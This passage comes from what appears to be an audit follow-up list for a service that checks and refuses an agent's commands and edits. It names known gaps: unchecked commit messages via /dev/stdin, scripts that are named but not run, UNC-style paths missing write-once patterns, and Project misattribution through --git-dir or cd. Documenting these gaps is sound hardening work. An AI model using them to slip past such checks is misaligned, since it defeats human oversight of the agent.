  autonomy rule still tries a path at every position of the text. The refusal says that the rule failed.
- A script that a command only names and the service has no right to read is not judged (2026-12-28, as before); one
  the command runs is refused. Nor is a data file that another program holds while the command uses its content. A
  commit message given by `/dev/stdin` or a descriptor is not checked either: it is not in the call.
- A lift reads every kill marker, however many (2026-12-28, read in the code, not run): a compromised service that
  leaves very many of them makes `sudo terroir resume` slow and large. Not cut at a number: a marker removed unread
  could be a revocation, lost without a word.
- The Project of a call (audit SEC-A04, review of 2026-12-19), one follow-up each:
  - `core.commit-forbidden` and `core.commit-message` read the directory of a commit from
    `CommitAnalysis.CommitDirectory` (one plain `-C`, by pattern), not from `GitCall.Directory`
    (several `-C` composed, quotes read), so the two readings can name different folders.
  - An edit whose `file_path` is spelled `\\?\X:\...` or `\\localhost\X$\...` names a local file
    the resolver and `core.write-once` do not map, so its Project and write-once patterns are missed.
  - `--git-dir`, `--work-tree`, a leading `cd` and `~` are not targets: a call that reaches a
    Project only through them is judged by the working directory's Project.
  - The two-Projects reason speaks of a call to "run once per Project", which reads oddly for a
    file tool (an edit names one file; its second Project is the working directory's).
  - Inside a quoted heredoc fed to a program that is not a shell (a python body, for one), the
    git words are read by a separate path that still drops every empty word, so a written
    `git -C "" push origin main` there may take `push` for the `-C` directory. Pre-existing on
    master. Fix direction: read those words through `KeepOptionValues` too.
